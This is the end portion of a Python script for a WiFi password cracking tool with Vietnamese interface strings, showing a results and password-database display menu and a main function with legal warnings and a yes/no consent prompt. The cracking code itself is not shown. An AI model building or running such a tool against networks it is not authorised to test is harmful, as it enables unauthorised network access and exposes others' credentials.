                    with open("wifi_cracking_results.txt", "r", encoding="utf-8") as f:
                        print(f.read())
                else:
                    print(f"[-] {self.get_text('no_results', 'Không tìm thấy kết quả đã lưu')}")
                
                # Also show shared database stats
                if self.wifi_password_db:
                    print(f"\n[+] {self.get_text('database_stats', 'Cơ sở dữ liệu mật khẩu WiFi chia sẻ')}: {len(self.wifi_password_db)} {self.get_text('ssids_in_db', 'SSID trong cơ sở dữ liệu')}")
                    print(f"[+] {self.get_text('top_ssids', 'Top 10 SSID trong cơ sở dữ liệu')}:")
                    for i, (ssid, passwords) in enumerate(list(self.wifi_password_db.items())[:10], 1):
                        print(f"    {i}. {ssid}: {len(passwords)} {self.get_text('password_count', 'mật khẩu')}")
            
            else:
                print(f"[-] {self.get_text('invalid_choice', 'Lựa chọn không hợp lệ!')}")

def main():
    """Main function with enhanced warnings"""
    # Initialize cracker to load languages
    cracker = WiFiPasswordCracker()
    
    print(f"🔐 {cracker.get_text('warning_title', 'ADVANCED WiFi PASSWORD CRACKING TOOL')}")
    print("=" * 70)
    print(cracker.get_text('copyright', 'Copyright (c) 2025 QTUSDEV'))
    print(cracker.get_text('website', 'Website: https://qtusdev.website'))
    print(cracker.get_text('author', 'Author: QTUSDEV Team'))
    print("=" * 70)
    print(cracker.get_text('warning_edu', '⚠️  WARNING: For educational and authorized testing only!'))
    print(cracker.get_text('warning_legal', '⚠️  LEGAL: Only use on networks you own or have permission to test!'))
    print(cracker.get_text('warning_ethical', '⚠️  ETHICAL: Respect privacy and follow all applicable laws!'))
    print("=" * 70)
    
    consent = input(f"\n{cracker.get_text('consent_question', 'Do you understand and agree to use this tool ethically? (yes/no): ')}")
    if consent.lower() != 'yes':
        print(cracker.get_text('exiting', 'Exiting...'))
        return
    
    try:
        cracker.run()
    except KeyboardInterrupt:
        print(f"\n[!] {cracker.get_text('tool_stopped', 'Tool stopped by user')}")
    except Exception as e:
        print(f"[-] {cracker.get_text('unexpected_error', 'Unexpected error')}: {e}")
    finally:
        input(f"\n{cracker.get_text('press_enter', 'Press Enter to exit...')}")

if __name__ == "__main__":
    main()